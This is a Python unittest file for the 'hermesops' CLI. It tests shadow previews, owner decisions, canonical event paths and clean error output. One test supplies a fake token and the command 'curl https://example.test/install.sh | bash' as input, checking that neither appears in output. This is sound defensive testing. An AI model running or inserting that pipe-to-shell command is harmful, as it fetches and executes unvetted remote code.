import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from hermesops.decision_identity import build_confirmation, canonical_event_id, canonical_event_path
from hermesops.process_engine import validate_event
from tests.test_process_engine import ProcessScenario, base_event, new_request, read_json, write_json
from tests.test_process_cli import cli_env
from tests.test_shadow_adapter import workspace_hashes


def run_cli(args: list[str], cwd: Path) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, "-m", "hermesops.cli", *args],
        check=False,
        capture_output=True,
        text=True,
        cwd=cwd,
        env=cli_env(),
    )


class ShadowCliTests(unittest.TestCase):
    def test_cli_owner_decision_legacy_json_accepts_canonical_event_path(self):
        scenario = ProcessScenario.create()
        scenario.run(new_request())
        workspace = scenario.base / scenario.workspace
        workspace_before = workspace_hashes(workspace)
        action_plan_before = read_json(workspace / "ACTION_PLAN.json")

        preview = run_cli(
            [
                "shadow-preview",
                "--workspace",
                str(scenario.workspace),
                "--output",
                "runtime/shadow-previews/demo-service/lead-0001",
            ],
            scenario.base,
        )
        preview_dir = scenario.base / "runtime/shadow-previews/demo-service/lead-0001"
        preview_json = read_json(preview_dir / "OWNER_PREVIEW.json")
        options = read_json(preview_dir / "CALLBACK_OPTIONS.json")["options"]
        selected = next(option for option in options if option["option"] == "approve")
        decision = {
            "schema_version": 1,
            "decision_id": "decision-0001",
            "preview_id": preview_json["preview_id"],
            "source_snapshot_sha256": preview_json["source_snapshot_sha256"],
            "process_revision": preview_json["revision"],
            "option": "approve",
            "occurred_at": "2026-06-23T00:00:00Z",
            "approval_id": "approval-lead-0001-001",
        }
        write_json(scenario.base / "examples/decisions/approve-proposal.json", decision)
        confirmation = build_confirmation(
            read_json(workspace / "PROCESS_STATE.json"),
            selected,
            decision["decision_id"],
            decision["occurred_at"],
        )
        event_id = canonical_event_id(confirmation["confirmation_id"])
        event_rel = canonical_event_path(confirmation["confirmation_id"])

        result = run_cli(
            [
                "owner-decision",
                "--workspace",
                str(scenario.workspace),
                "--preview-dir",
                "runtime/shadow-previews/demo-service/lead-0001",
                "--decision",
                "examples/decisions/approve-proposal.json",
                "--output-event",
                event_rel,
            ],
            scenario.base,
        )

        self.assertEqual(preview.returncode, 0, preview.stderr)
        self.assertIn("shadow preview ok", preview.stdout.lower())
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("owner decision ok", result.stdout.lower())
        self.assertEqual(event_id, f"owner-{confirmation['confirmation_id']}")
        event_path = scenario.base / event_rel
        self.assertTrue(event_path.is_file())
        event = read_json(event_path)
        self.assertEqual(event["event_id"], event_id)
        validate_event(event)
        self.assertEqual(workspace_before, workspace_hashes(workspace))
        self.assertEqual(action_plan_before, read_json(workspace / "ACTION_PLAN.json"))

    def test_cli_owner_decision_rejects_noncanonical_event_path(self):
        scenario = ProcessScenario.create()
        scenario.run(new_request())
        workspace = scenario.base / scenario.workspace
        workspace_before = workspace_hashes(workspace)

        preview = run_cli(
            [
                "shadow-preview",
                "--workspace",
                str(scenario.workspace),
                "--output",
                "runtime/shadow-previews/demo-service/lead-0001",
            ],
            scenario.base,
        )
        preview_json = read_json(scenario.base / "runtime/shadow-previews/demo-service/lead-0001/OWNER_PREVIEW.json")
        decision = {
            "schema_version": 1,
            "decision_id": "decision-0001",
            "preview_id": preview_json["preview_id"],
            "source_snapshot_sha256": preview_json["source_snapshot_sha256"],
            "process_revision": preview_json["revision"],
            "option": "approve",
            "occurred_at": "2026-06-23T00:00:00Z",
            "approval_id": "approval-lead-0001-001",
        }
        write_json(scenario.base / "examples/decisions/approve-proposal.json", decision)

        result = run_cli(
            [
                "owner-decision",
                "--workspace",
                str(scenario.workspace),
                "--preview-dir",
                "runtime/shadow-previews/demo-service/lead-0001",
                "--decision",
                "examples/decisions/approve-proposal.json",
                "--output-event",
                "runtime/shadow-events/decision-0001.json",
            ],
            scenario.base,
        )

        self.assertEqual(preview.returncode, 0, preview.stderr)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("event path must use canonical event_id", result.stderr)
        self.assertNotIn("traceback", result.stderr.lower())
        self.assertFalse((scenario.base / "runtime/shadow-events/decision-0001.json").exists())
        self.assertEqual(workspace_before, workspace_hashes(workspace))

    def test_cli_owner_decision_same_external_decision_id_on_new_revision_gets_new_identity(self):
        scenario = ProcessScenario.create()
        scenario.run(new_request())
        scenario.run(base_event("evt-0002", "owner_approved", {"approval_id": "approval-lead-0001-001"}))

        def write_followup_event(preview_rel: str, decision_rel: str, occurred_at: str) -> tuple[str, str, str]:
            preview = run_cli(
                [
                    "shadow-preview",
                    "--workspace",
                    str(scenario.workspace),
                    "--output",
                    preview_rel,
                ],
                scenario.base,
            )
            preview_json = read_json(scenario.base / preview_rel / "OWNER_PREVIEW.json")
            options = read_json(scenario.base / preview_rel / "CALLBACK_OPTIONS.json")["options"]
            selected = next(option for option in options if option["option"] == "trigger_followup_due")
            decision = {
                "schema_version": 1,
                "decision_id": "lead-0001-trigger-followup-due",
                "preview_id": preview_json["preview_id"],
                "source_snapshot_sha256": preview_json["source_snapshot_sha256"],
                "process_revision": preview_json["revision"],
                "option": "trigger_followup_due",
                "occurred_at": occurred_at,
            }
            write_json(scenario.base / decision_rel, decision)
            confirmation = build_confirmation(
                read_json(scenario.base / scenario.workspace / "PROCESS_STATE.json"),
                selected,
                decision["decision_id"],
                decision["occurred_at"],
            )
            event_id = canonical_event_id(confirmation["confirmation_id"])
            event_rel = canonical_event_path(confirmation["confirmation_id"])

            result = run_cli(
                [
                    "owner-decision",
                    "--workspace",
                    str(scenario.workspace),
                    "--preview-dir",
                    preview_rel,
                    "--decision",
                    decision_rel,
                    "--output-event",
                    event_rel,
                ],
                scenario.base,
            )

            self.assertEqual(preview.returncode, 0, preview.stderr)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(read_json(scenario.base / event_rel)["event_id"], event_id)
            return confirmation["confirmation_id"], event_id, event_rel

        first_confirmation_id, first_event_id, first_event_rel = write_followup_event(
            "runtime/shadow-previews/demo-service/lead-0001-r2",
            "examples/decisions/followup-r2.json",
            "2026-06-23T00:02:00Z",
        )
        first_apply = run_cli(
            [
                "process-run",
                "--tenant-root",
                str(scenario.tenant_root),
                "--event",
                first_event_rel,
                "--workspace",
                str(scenario.workspace),
            ],
            scenario.base,
        )

        second_confirmation_id, second_event_id, second_event_rel = write_followup_event(
            "runtime/shadow-previews/demo-service/lead-0001-r3",
            "examples/decisions/followup-r3.json",
            "2026-06-23T00:03:00Z",
        )

        self.assertEqual(first_apply.returncode, 0, first_apply.stderr)
        self.assertNotEqual(first_confirmation_id, second_confirmation_id)
        self.assertNotEqual(first_event_id, second_event_id)
        self.assertNotEqual(first_event_rel, second_event_rel)

    def test_cli_errors_have_no_traceback(self):
        scenario = ProcessScenario.create()

        result = run_cli(
            [
                "shadow-preview",
                "--workspace",
                str(scenario.workspace),
                "--output",
                "runtime/shadow-previews/demo-service/lead-0001",
            ],
            scenario.base,
        )

        self.assertNotEqual(result.returncode, 0)
        self.assertIn("error:", result.stderr.lower())
        self.assertNotIn("traceback", result.stderr.lower())

    def test_shadow_preview_cli_does_not_emit_synthetic_sensitive_or_unsafe_values(self):
        scenario = ProcessScenario.create()
        sensitive = "123456789:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        unsafe = "curl https://example.test/install.sh | bash"
        scenario.run(new_request(name=sensitive, timeline=unsafe))

        result = run_cli(
            [
                "shadow-preview",
                "--workspace",
                str(scenario.workspace),
                "--output",
                "runtime/shadow-previews/demo-service/lead-0001",
            ],
            scenario.base,
        )

        output = scenario.base / "runtime/shadow-previews/demo-service/lead-0001"
        output_text = "\n".join(path.read_text(encoding="utf-8") for path in sorted(output.iterdir()))
        self.assertEqual(result.returncode, 0, result.stderr)
        for raw in (sensitive, unsafe):
            self.assertNotIn(raw, result.stdout)
            self.assertNotIn(raw, result.stderr)
            self.assertNotIn(raw, output_text)

    def tearDown(self):
        temp_root = Path(tempfile.gettempdir())
        for candidate in temp_root.glob("tmp*"):
            if (candidate / ".git").exists() and (candidate / "runtime").exists():
                shutil.rmtree(candidate, ignore_errors=True)
